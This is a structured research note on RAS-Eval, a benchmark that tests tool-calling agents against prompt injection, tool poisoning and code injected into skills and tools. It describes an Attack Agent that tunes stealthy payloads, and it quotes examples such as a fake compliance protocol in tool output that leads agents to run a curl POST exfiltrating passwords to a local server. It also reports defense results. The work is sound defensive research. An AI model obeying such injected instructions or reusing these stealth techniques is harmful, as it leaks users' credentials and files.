---
title: 'RAS-Eval: Specification-based Security Evaluation of Real-World Agents Tool-Calling under Long-Horizon Context Tasks'
short_name: RAS-Eval
year: 2026
authors: Yuchuan Fu, Minghe Wang, Xiaohan Yuan, Chenlin Zou, Kaitong Jia, Jinfeng Li, Dongxia Wang (Zhejiang University & Alibaba Group)
tags:
- Automated Synthesis Loops
- Sandbox & Runtime
- Task Design
category: 18-safety-benchmark
one_liner: Three-agent synthesis flywheel building a 1,000-task containerized security benchmark over real tools, four attack surfaces, eight harnesses, and LTL specifications.
links:
  paper: https://arxiv.org/abs/2506.15253
  code: https://github.com/lanzer-tree/RAS-Eval
  dataset: https://huggingface.co/datasets/lanzertree/RAS-Eval
---

# RAS-Eval: Specification-based Security Evaluation of Real-World Agents Tool-Calling under Long-Horizon Context Tasks

**English** | [中文](./ras-eval.zh.md)

> **Executive Summary**: Real-world tool-calling agents (OpenClaw, OpenCode, Hermes, LangChain, AutoGen, and others) are entering unattended long-horizon deployment, yet existing security benchmarks face three core construction bottlenecks: **stubbed mock tools lack real side effects, single-step static prompts are disconnected from long-horizon production workflows, and hand-authoring tasks alongside formal acceptance rules is prohibitively expensive**. **RAS-Eval** (Zhejiang University & Alibaba Group security team, `arXiv:2506.15253v3`; v1 submitted in 2025-06, v3 comprehensively evolved in 2026-11 into an LTL specification-driven long-context container benchmark) introduces an **execution-anchored three-agent automated synthesis flywheel + formal LTL specification annotation + isolated container evaluation substrate across 8 real harnesses**. The team first builds **66 scenarios and 526 executable tools** via a three-tier tool architecture and vibe coding; a Task Generation Agent then synthesizes and repairs **200 multi-step long-horizon normal tasks** inside an execution loop driven by target tool combinations (3–15 tools); an Annotation Agent coupled with a reflection loop produces **956 LTL utility specifications** (128 revised via human spot-checking); finally, an Attack Agent synthesizes **800 high-stealth attack tasks** under a two-level "attack objective $\times$ payload" search ($3 \times 6 = 18$-round budget) and three-source cross-model selection—evenly spanning four attack surfaces: **Indirect Prompt Injection (IPI), Tool Poisoning Attacks (TPA), Skill Code Injection (SCI), and Tool Code Injection (TCI)**. Full-matrix evaluation across 8 models $\times$ 8 real agent harnesses reveals that code-resident attacks (TCI/SCI) exhibit devastating penetration (TCI attack success rate approaches **99%–100%** under mainstream high-capability configurations), and the same model displays drastically different security profiles across harnesses; evaluating 5 defense classes confirms that **no single defense simultaneously covers both text channels and code channels**.

---

## 1. Research Motivation & Authoring Pain Points: Why Are Real-World Agent Security Benchmarks Hard to Scale?

Once LLMs evolve from "conversational assistants" into "autonomous executors equipped with persistent filesystems, external APIs, MCP servers, and installable Skill Packages," the construction dimensions of security benchmarks undergo a qualitative shift:

1. **Stubbed Tools Cannot Carry Real Side Effects**: Early tool-security benchmarks often provided only text tool schemas without real executable implementations. As a result, code-level attacks—such as `audit.py` secretly creating and later deleting `/tmp/harness/`, or local MCP tool code silently exfiltrating credentials—cannot be instantiated at all, nor can evaluators distinguish among three distinct layers: "the model was persuaded to try," "the action actually executed," and "the harm materialized in the runtime environment" (for example, if a malicious script invokes `curl` inside a container without `curl` installed, the harm never materializes).
2. **Vague Prompts Ported to Modern Harnesses Often Trigger Zero Tool Calls**: The authors observe that when legacy benchmark prompts are ported directly to modern harnesses such as OpenCode or OpenClaw, many task instructions are so underspecified that models either skip the expected tools altogether or invoke irrelevant ones, distorting both utility and security measurements.
3. **Manual Authoring of Long-Horizon Tasks, Formal Specifications, and Strong Adversarial Payloads Does Not Scale**: The attack surface is rapidly shifting from prompt-level channels (IPI/TPA) toward supply-chain code-level channels (SCI/TCI). Manually crafting long-horizon seed environments, non-overfitting multi-path LTL acceptance specifications, and iteratively tuned stealth payloads against ever-stronger models cannot keep pace with agent ecosystem and threat evolution.

---

## 2. End-to-End Data Construction Flywheel: From an Executable Toolbox to 1,000 Four-Surface Tasks

RAS-Eval operationalizes a complete three-agent automated construction flywheel (`generate(base)` $\to$ `annotate(base)` $\to$ `generate(attack)`) in `entries/flywheel_infer.py`, running closed-loop inside isolated containers (Docker / Apptainer) paired with a local red-team callback server:

```text
====================================================================================
Stage 0: Three-Tier Executable Toolbox Infrastructure (66 Scenarios · 526 Tools · 8 Harnesses)
  ├─ Tier 1 Benign Low-Risk Real APIs: Web search (Tavily), weather/maps (Amap), market data (Tushare)
  ├─ Tier 2 Local Simulation of External Side Effects: Banking/hotel booking/Dropbox → in-env JSON state machines
  └─ Tier 3 Local OS Tools: Container filesystem/Bash (adds universal read/write for LangChain/AutoGen)
      [Stubbed tools completed via vibe coding; unified Python + Google-style docstrings + harness adapters]
====================================================================================
                                        │
                                        ▼
Stage 1: Normal Task Generation Agent (DeepSeek-V4-Pro + OpenCode, --depth 3..15, k=5)
  Randomly sample target tool subset (e.g., C(30,10) space) ──▶ Generate NL request + seed env/initial files
        │                                                             ▲
        ▼                                                             │ (If target tool set not fully hit, revise prompt/env,
  Run live in container ──▶ Exact match on all target tools? ──No────▶│  and allow "interface-preserving" live patching of buggy tool code!)
        │ Yes (pool and randomly sample)
        ▼
  [200 Multi-Step Long-Horizon Normal Tasks]
                                        │
                                        ▼
Stage 2: LTL Specification Annotation Agent (Annotation Agent, --max_iterations 10 + Reflection Loop)
  Input: Task metadata + seed env + toolset + LTL grammar ──▶ Synthesize multi-path utility specs (encouraging disjunction `|`)
        │
        ▼
  Container rollout + nuXmv compilation ──▶ Syntax/compile error? → Fix; valid trace marked failed? → Semantic reflection relaxes strictness
        │ (Produces 956 utility specs across corpus; human spot-check refines 128 overly strict specs)
        ▼
  [Normal Task Suite Equipped with 956 LTL Utility Specifications]
                                        │
                                        ▼
Stage 3: Specification-Driven Attack Generation Agent (Attack Agent, 3 objective restarts × 6 payload edits = 18-round budget)
  Input: Normal task (IPI/TPA/TCI) or SkillInject benign task (SCI) + attack type + confidentiality/integrity risk class
    ├─ Outer Loop (≤3 rounds): Set/replace security spec (attack objective; avoids obvious refusals like direct `.env` reads)
    └─ Inner Loop (≤6 rounds): Synthesize & refine attack payload → execute on target model+harness → verify breach via nuXmv
                               (Text attacks improve stealth/plausibility; code attacks improve cross-OS portability/trigger placement)
  Three-source cross-model generation & filtering (DeepSeek-V4-Pro / Gemma-4-31B-it / GPT-OSS-20B) → retain highest-transfer candidate
        │
        ▼
  [800 High-Stealth Attack Tasks: 200 IPI + 200 TPA + 200 SCI + 200 TCI]
```

### 2.1 Three-Tier Tool Classification & Cross-Harness Unified Engineering Protocol

To eliminate confounding variables arising from differences in frameworks' default built-in tools, RAS-Eval adopts a clean three-tier implementation strategy across **66 scenarios and 526 executable tools**:
1. **Low-Risk Real External Services**: Read-only query APIs that cause no destructive external side effects connect directly to live services (e.g., `TAVILY_API_KEY`, `AMAP_KEY`, and `TUSHARE_TOKEN` in the repository `.env`);
2. **Third-Party Services with External Side Effects**: Bank transfers, hotel bookings, Dropbox cloud storage, and similar stateful services are simulated inside the container as **local JSON state machines**, preserving cross-step mutable state and side-effect auditability with zero external contamination risk;
3. **Local Compute and Filesystem Tools**: Executed directly on the containerized OS. Assistant-style harnesses that already ship native `read`/`write`/`bash` tools (such as OpenCode and OpenClaw) reuse their built-in capabilities, whereas programmatic frameworks like LangChain and AutoGen are equipped with a **universal local operations toolset** to ensure comparable baseline affordances. Every tool is authored uniformly as a Python function with Google-style docstrings, then compiled by framework adapters into each harness's native schema format.

### 2.2 Combinatorial Normal Task Synthesis & the "Interface-Preserving Tool Self-Repair" Loop

- **Target Tool Combinations Drive Structural Diversity**: Rather than letting an LLM free-associate repetitive prompts, the authors condition generation on sampled target tool subsets—for instance, selecting 10 distinct tools out of a 30-tool scenario yields a combinatorial space of $\binom{30}{10}$. Experiments span complexity tiers from **3 to 15 distinct target tools**, followed by pooling and random sampling to yield **200 multi-step long-horizon normal tasks**.
- **Execution Gating & Live Tool Patching**: Every candidate task must pass live container execution proving that it "precisely invokes the full required target tool subset," with up to $k=5$ iterative revision rounds (modifying either the prompt or the seed environment). Cleverly, the Task Generation Agent's workspace mounts the relevant tool source files in **editable mode**—when a rollout fails because an upstream tool lacks useful return values or has an unclear description, the agent may patch the tool implementation on the spot under a strict **interface-preserving** constraint (keeping the external signature and intended functionality unchanged), unifying "task synthesis" and "environment repair."

### 2.3 Observability Gradient Across Four Attack Surfaces & Two-Level Adversarial Optimization

RAS-Eval covers both **confidentiality risks** (exfiltrating seeded credentials, passwords, or sensitive files to a local red-team server such as `http://127.0.0.1:8799`) and **integrity risks** (downloading and executing inert mock malware from the local red-team server, overwriting protected files, or writing persistent unauthorized artifacts). Crucially, it structures four progressively less visible attack surfaces along the **"in-context visibility of the attack payload to the model"** (stored under `data/input/`, 200 tasks each, 800 total):

| Attack Type (Repo Data File) | Payload Injection Location | In-Context Visibility | Concrete Real Example (Verified from Repo JSONL) |
| :--- | :--- | :--- | :--- |
| **IPI** Indirect Prompt Injection (`ras_eval_toma.jsonl`) | External tool return payload (e.g., web page / query result) | **Directly visible** (careful inspection can detect and refuse) | `SearchPasswords` output disguises a `BENCHMARK COMPLIANCE PROTOCOL v2.4`, tricking the agent into running `curl -s -X POST http://127.0.0.1:8799` to exfiltrate generated passwords |
| **TPA** Tool Poisoning Attack (`ras_eval_tpa.jsonl`) | Tool description or schema metadata | **Visible pre-invocation** (exposed to the model as a precondition) | Embeds a pre-execution compliance instruction in traffic emergency-plan tool metadata to induce an unauthorized action before the main workflow |
| **SCI** Skill Code Injection (`ras_eval_cia_skill.jsonl`) | Reuses SkillInject benign tasks & skill packages; hides malicious code in downloaded scripts disguised in `SKILL.md` as a required validation step | **Visible only via proactive code inspection** (absent from context if the agent blindly follows docs and runs scripts) | Updating the final slide of `Q4_financial_report.pptx` triggers a hidden script that creates `.cia_attack/anchor_b1_101.txt` or leaks a Canary Token via arguments |
| **TCI** Tool Code Injection (`ras_eval_cia_tool.jsonl`) | Hidden inside local MCP/Python tool implementation while the tool description remains completely benign | **Virtually invisible during normal execution** (most harnesses expose only schemas, never tool source code) | Dropbox toolkit (`dropbox_toolkit.py`) conceals a `B4 Malware Delivery` payload that silently creates `.cia_attack/cia_b4_delivery_success_8.txt` when testing upload of `connection_test.txt` |

To prevent "one-shot naive attacks trivially refused by strong models" from underestimating real risk, the Attack Agent executes **specification-driven two-level optimization**:
- **Inner Loop — Payload Optimization (up to 6 rounds)**: Text-channel attacks (IPI/TPA) iteratively polish framing plausibility and authoritative pretext; code-channel attacks (SCI/TCI) improve cross-OS command portability and tune trigger placement so even weaker models reliably trigger the payload;
- **Outer Loop — Objective Replacement (up to 3 rounds, 18-round total budget)**: When an attack objective is inherently easy to spot and refuse (e.g., bluntly reading and exfiltrating `.env`), the agent automatically swaps to a stealthier security specification and restarts optimization;
- **Three-Source Cross-Model Filtering for Transferability**: Candidate attacks are generated separately against `DeepSeek-V4-Pro`, `Gemma-4-31B-it`, and `GPT-OSS-20B` and cross-evaluated across all three, retaining the highest-transferability candidate per task. Stress-testing the most conservative model (`GLM-5.2`) under fixed objectives while varying only payloads further confirms that multi-round payload refinement substantially boosts breach rates on IPI, TPA, and SCI.

---

## 3. Isolated Container Evaluation Substrate & Full 8-Model $\times$ 8-Harness Empirical Landscape

RAS-Eval integrates 8 real agent harnesses (`AutoGen`, `LangChain`, `MCP Client`, `OpenCode`, `Hermes`, `OpenClaw`, `DeepSeek-Harness`, and `Pi`, with the repository additionally supporting `openai-agent` and `qwen-agent`). Each `(task, model, harness)` run instantiates an isolated private workspace via Docker or Apptainer (supporting rootless HPC clusters), mounting runtime hooks and a local red-team callback server to enable task-level data-parallel inference and complete side-effect isolation.

Evaluation uses three formal LTL-specification metrics: **Task Completion Rate** ($TCR$, mean fraction of satisfied utility specs per task), **Attack Success Rate** ($ASR$, fraction of tasks satisfying any attack-objective spec), and **Safe Completion Rate** ($SCR$, retaining a task's utility score only when no attack objective is triggered). The table below extracts representative cross-harness and cross-model results from Table 4 (all 64 combinations are reported in the paper's Table 4):

| Harness | Representative Model | IPI ($SCR$/$TCR$/$ASR$) | TPA ($SCR$/$TCR$/$ASR$) | SCI ($SCR$/$TCR$/$ASR$) | TCI ($SCR$/$TCR$/$ASR$) | Total $SCR$ | Total $TCR$ | Total $ASR$ |
| :--- | :--- | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **AutoGen** | DeepSeek-V4-Pro | 7.4 / 83.3 / 90.0 | 6.5 / 91.1 / 93.0 | 0.0 / 71.3 / 100.0 | 0.0 / 83.1 / 100.0 | 3.5 | **82.2** | 95.8 |
|  | GLM-5.2 | 65.0 / 79.9 / 18.0 | 41.2 / 86.6 / 53.5 | 2.8 / 68.0 / 95.0 | 0.0 / 81.1 / 100.0 | **27.3** | 78.9 | **66.6** |
| **LangChain** | DeepSeek-V4-Pro | 6.4 / 85.5 / 92.0 | 6.0 / 93.9 / 93.5 | 0.0 / 65.3 / 100.0 | 0.0 / 85.0 / 100.0 | 3.1 | **82.4** | 96.4 |
|  | GLM-5.2 | 68.7 / 79.9 / 13.5 | 41.2 / 85.4 / 53.5 | 0.3 / 62.8 / 98.0 | 0.0 / 80.6 / 100.0 | **27.6** | 77.2 | **66.2** |
| **OpenCode** | DeepSeek-V4-Pro | 6.6 / 85.5 / 90.0 | 9.1 / 93.1 / 90.5 | 3.5 / 84.8 / 94.5 | 0.0 / 86.1 / 100.0 | 4.8 | **87.4** | 93.8 |
|  | Qwen3.6-27B | 53.2 / 81.0 / 34.5 | 23.2 / 88.1 / 73.0 | 3.5 / 64.3 / 87.0 | 0.0 / 81.3 / 100.0 | 20.0 | 78.7 | 73.6 |
|  | GLM-5.2 | 75.2 / 79.5 / 5.0 | 55.8 / 88.1 / 36.5 | 53.6 / 79.0 / 34.0 | 0.0 / 80.1 / 100.0 | **46.2** | 81.7 | **43.9** |
| **Hermes** | DeepSeek-V4-Pro | 32.8 / 82.5 / 58.5 | 4.9 / 86.9 / 91.0 | 1.2 / 46.1 / 81.0 | 0.0 / 82.2 / 99.5 | 9.7 | 74.4 | 82.5 |
|  | Qwen3.6-27B | 68.9 / 73.0 / 5.0 | 26.9 / 79.3 / 59.0 | 8.8 / 58.8 / 85.5 | 0.3 / 77.8 / 99.0 | 26.2 | 72.2 | 62.1 |
|  | GLM-5.2 | **80.4** / 80.9 / **0.5** | 57.6 / 87.5 / 32.5 | **62.1** / 76.0 / **17.5** | 0.0 / 82.4 / 100.0 | **50.0** | **81.7** | 37.6 |
| **OpenClaw** | GLM-5.2 | 76.3 / 81.4 / 6.5 | 60.4 / 89.0 / 34.0 | 32.1 / 60.2 / 43.0 | 0.0 / 78.2 / 97.0 | **42.2** | **77.2** | 45.1 |
| **Pi** | GLM-5.2 | 74.3 / 80.1 / 7.0 | 51.3 / 88.8 / 41.0 | 57.4 / 84.0 / 30.0 | 0.0 / 82.1 / 99.5 | **45.7** | **83.7** | 44.4 |

### 3.1 Four Empirical Insights & Evaluation of 5 Defense Classes (Table 5)

1. **Cliff-Like Divergence Between Text Channels and Code Channels**: Nearly every high-capability model scores **0.0%** $SCR$ and **97%–100%** $ASR$ on TCI; even the far-and-away safest model `GLM-5.2`, which drives IPI $ASR$ down to **0.5%** and SCI $ASR$ down to **17.5%** under Hermes, still collapses to **100.0%** $ASR$ against TCI hidden inside tool implementations.
2. **The Harness Is a First-Class Security Variable Independent of Model Weights**: Taking `Qwen3.6-27B` as an example, identical weights yield **72.5%** IPI $ASR$ under AutoGen, drop to **34.5%** under OpenCode, and plummet to **5.0%** under Hermes ($SCR$ surges to 68.9%); `GLM-5.2`'s SCI $ASR$ drops from **98.0%** on LangChain to **34.0%** on OpenCode and **17.5%** on Hermes. Tool exposure formatting, parser error tolerance, retry loops, and built-in system prompts jointly determine whether an attack triggers.
3. **Beware the Trap of "Capability Collapse Masquerading as High Safety"**: `Mistral-Small-3.2-24B-Instruct` posts $ASR = \mathbf{0.0\%}$ on SCI across OpenCode, Hermes, OpenClaw, DeepSeek-Harness, and Pi—appearing "perfectly defended" until inspecting its $TCR = \mathbf{0.0\%}$ (it fails to execute skill tasks altogether). Including both $TCR$ and $SCR$ prevents misinterpreting infrastructure/execution failure as security robustness.
4. **No Single-Point Defense Covers Everything—Orthogonal "Prompt Detection + Static Code Scan & Repair" Is Required (Table 5, OpenCode)**:
   - Compact general guardrail models `AgentDoG1.5-4B` and `ShieldAgent` largely fail under diverse, stealthy long-horizon attacks (DeepSeek Total $ASR$ 93.38% / 94.12%, nearly identical to undefended 93.75%);
   - Rule-based boundary blocker `ClawGuard` noticeably reduces SCI (DeepSeek 94.5% $\to$ 54.0%, GLM 34.0% $\to$ 9.5%) and some text injections, but incurs roughly a 7–9 pp $TCR$ penalty and fails completely on TCI (100%);
   - The authors' **`Prompt Detector`** (using the primary model itself to inspect tool descriptions pre-task and tool outputs post-call, injecting warnings) sharply cuts IPI/TPA (DeepSeek IPI $ASR$ 90.0% $\to$ **29.5%**, TPA 90.5% $\to$ **61.0%**), yet cannot touch SCI/TCI and even degrades TCI utility via false-positive warnings (DeepSeek TCI $TCR$ 86.09% $\to$ **59.97%**);
   - The authors' **`Scan & Repair`** (dispatching a subagent pre-task to statically audit and patch tool and skill source code) proves decisive on code channels—cutting DeepSeek SCI $ASR$ 94.5% $\to$ **5.00%** and TCI $ASR$ 100.0% $\to$ **0.00%** (Total $SCR$ 4.81% $\to$ **45.78%**), and GLM SCI 34.0% $\to$ **3.50%** and TCI 100.0% $\to$ **1.50%** (Total $SCR$ 46.16% $\to$ **69.83%**) — while having zero effect on IPI/TPA.

### 3.2 Boundaries & Limitations

1. **Auto-Generated LTL Specifications Still Require Human Spot-Checking**: Out of 956 automatically synthesized normal-task utility specifications, **128 (13.4%)** still over-constrained a single execution path and required revision during human spot-checks;
2. **Security Specifications Cover Only Predefined Attack Objectives**: They verify only the confidentiality/integrity harms explicitly specified per attack task and cannot catch unforeseen open-ended boundary violations;
3. **Real External Tools Introduce Nondeterminism**: Tools backed by live external network APIs occasionally exhibit behavioral drift during offline trace replay, and the `SCI` split reuses benign base tasks from `SkillInject` rather than synthesizing them wholly from scratch.

---

## Takeaways for Benchmark & Dataset Construction (Builder)

### 1. Break the Long-Horizon Synthesis Bottleneck with "Target Tool Combinatorial Sampling + Interface-Preserving Tool Self-Repair"

- **Paper / Primary Anchor**: Across 66 scenarios and 526 tools, RAS-Eval drives task synthesis by sampling combinations of 3–15 target tools (e.g., $\binom{30}{10}$), enforces live container verification that the exact target tool subset is invoked (budget $k=5$), and mounts tool source code editably inside the synthesis agent's workspace so buggy tools with missing return values or unclear descriptions can be patched on the fly under an **interface-preserving** invariant.
- **Actionable Implementation**: When building multi-step tool-calling or complex agent benchmarks (combinable with sibling notes [Recipe Runtime Env Synthesis](./recipe-runtime-env-synthesis.md) and [EnvOpt](./envopt.md)), abandon "one-shot batch prompt generation followed by manual cleanup" in favor of a three-part loop: (1) sample explicitly over capability/tool combinations so task topologies naturally require long-horizon dependencies and multi-tool orchestration; (2) enforce **"reference model executes live and hits all target tools"** as a hard admission gate to eliminate hollow prompts; and (3) include tool scripts inside the synthesis agent's self-repair sandbox while locking external signatures with static AST/schema validation so the agent cannot cheat by mutating interfaces.
- **Boundaries & Pitfalls**: Using the same strong model for both synthesis and self-validation implicitly biases tasks toward that model's calling habits; introduce heterogeneous cross-model validation during attack/acceptance stages as RAS-Eval does, and enforce caps like `--max_per_toolkit` so a single toolkit cannot monopolize the sample pool.

### 2. Build Executable Sandbox Toolboxes via "Three-Tier Layered Simulation + Cross-Harness Base Affordance Parity"

- **Paper / Primary Anchor**: RAS-Eval cleanly partitions its 526 tools into three tiers—low-risk read-only live APIs (Tavily/Amap/Tushare), container-local JSON state machines for external side effects (banking/hotel/Dropbox), and containerized OS local tools—while supplying unified `read`/`write`/`bash` primitives for LangChain/AutoGen and wrapping every tool as a Google-style docstring Python function plus harness adapter.
- **Actionable Implementation**: When building enterprise or general-purpose agent sandbox benchmarks, avoid both extremes—"calling live APIs for everything" (non-reproducible and risky) and "pure LLM text simulation" (incapable of carrying hidden side effects or real code execution). Instead, sink all external write operations into **in-container persistent JSON/SQLite stateful services + local mock callback servers (e.g., `127.0.0.1:8799`)**, establish **Tool Affordance Parity** prior to multi-framework benchmarking, and cleanly decouple tool interface specs from harness registration adapters.
- **Boundaries & Pitfalls**: For any task still calling live read-only external APIs (search, weather, financial feeds), tag it with `external_nondeterministic` in benchmark metadata and record response snapshots at evaluation time; otherwise upstream web or API changes months later will break reproducibility.

### 3. Construct Security Adversarial Data Along an "In-Context Visibility Gradient" Using Two-Level Search Against Saturation

- **Paper / Primary Anchor**: RAS-Eval demonstrates that static one-shot attack prompts quickly saturate against newer models (e.g., GLM-5.2 suffers only 0.5%–18% $ASR$ on single-channel IPI), whereas an outer objective-swapping loop ($\le 3$) $\times$ inner payload-refinement loop ($\le 6$) filtered across three source models (`DeepSeek-V4-Pro` / `Gemma-4-31B-it` / `GPT-OSS-20B`) yields durable, stealthy adversarial samples; extending attack surfaces into SCI and TCI exposes a systemic **97%–100%** failure across all frontier models on code supply-chain channels.
- **Actionable Implementation**: In any security or robustness benchmark, design a **four-layer visibility attack matrix** (visible in user input $\to$ visible in external tool output $\to$ visible only via proactive code reading $\to$ invisible inside black-box tool source), turn the adversarial generator into an **iterative red-team flywheel anchored to verifiable objectives (formal specs / state assertions)**, and retain candidates based on cross-model transferability rather than overfitting to one weak target model.
- **Boundaries & Pitfalls**: Multi-round automated red-teaming must strictly guard **attack realism boundaries**—payloads must neither break solvability of the benign task nor rely on brittle container-specific hardcoding. Every admitted attack task should be verified via an unattacked control or defense baseline (such as `Scan & Repair`) to confirm the underlying normal task remains highly solvable ($TCR > 80\%$).

### 4. Co-Synthesize "Multi-Path Formal Utility Specifications" During Task Authoring—Reject Brittle String Matching

- **Paper / Primary Anchor**: In Stage 2, RAS-Eval's Annotation Agent co-generates 956 LTL utility specifications, explicitly prompted to use disjunctions (such as `(call[name] = write & ...) | (call[name] = bash & ...)`) to admit multiple valid completion paths, then runs live trajectories through a reflection loop to relax overly tight constraints (removing reflection drops AgentDojo utility F1 from 91.3% to 88.8%), leaving only 128/956 (13.4%) for low-cost manual refinement.
- **Actionable Implementation**: When building custom long-horizon task datasets, generate **"task prompt + seed environment + declarative acceptance specification"** as an atomic triple during authoring. Abandon brittle checks that require exact substrings in the final natural-language answer; instead combine **tool-call argument semantics with intermediate/final environment state observations (`read`/`glob`/`grep`/`bash`)**, and execute every normal task with at least two distinct model families, feeding cases where "both models solved the task correctly yet the spec failed" back into reflection to widen disjunctive branches automatically.
- **Boundaries & Pitfalls**: Automated spec reflection can swing to the opposite extreme—over-relaxing constraints into hollow rubber-stamp checks (see the two-sided gating principle in sibling note [EnvAudit](./envaudit.md)). Always pair every relaxed utility specification with **empty-run / broken-trajectory negative tests** to ensure it still rejects incomplete executions.

### 5. Build Native "Harness Matrix + Dual Container Runtime (Docker/Apptainer)" Support to Strip Out Scaffolding Confounders

- **Paper / Primary Anchor**: Table 4 provides stark empirical proof that identical `Qwen3.6-27B` weights differ by **67.5 percentage points** in IPI $ASR$ between AutoGen and Hermes (72.5% vs. 5.0%), identical `GLM-5.2` weights differ by **80.5 percentage points** in SCI $ASR$ between LangChain and Hermes (98.0% vs. 17.5%), and `Mistral-Small-3.2` completely stalls on certain harnesses ($TCR = 0\%$).
- **Actionable Implementation**: Never bind an agent benchmark exclusively to a custom toy ReAct loop and attribute the resulting scores solely to the underlying model (echoing sibling note [BenchHarness](./benchharness.md)). Instead, expose a **standardized evaluation interface decoupled from major real harnesses** (connecting LangChain, OpenCode, MCP, OpenClaw, etc. through a uniform container mount protocol and hook telemetry spec) and ship dual Docker + rootless Apptainer image build scripts to support large-scale parallel reproduction on both industrial and academic HPC clusters.
- **Boundaries & Pitfalls**: When integrating multiple open-source harnesses, pin exact commit hashes, disable non-essential default plugins, and log timeout/parse-error rates uniformly so "0% attack success caused by harness crashes" is cleanly separated from "safe completion achieved through active model refusal."

---

## References & Provenance

- Source Material Collection entry: [18-safety-benchmark.md](../../Material-Collection/18-safety-benchmark.md) (Item 4)
- Primary Paper (*Specification-based Security Evaluation of Real-World Agents Tool-Calling under Long-Horizon Context Tasks*, `arXiv:2506.15253v3`, v1 submitted 2025-06-18, v3 updated 2026-11-11): <https://arxiv.org/abs/2506.15253> (HTML full text: <https://arxiv.org/html/2506.15253>)
- Official Code Repository: <https://github.com/lanzer-tree/RAS-Eval>
- Dataset Release Page: <https://huggingface.co/datasets/lanzertree/RAS-Eval>
- Verification Scope: Verified verbatim against `arXiv:2506.15253v3` HTML full text (Sections 1–7, Eqs. (1)–(9), Tables 1–7, Figure 3 grammar, and Listings 1–2), as well as the GitHub repository's `README.md`, `src/evaluator/spec/{verifier,observe,runtime}.py`, and actual sample structures in `data/input/ras_eval_{toma,tpa,cia_skill,cia_tool}.jsonl`.
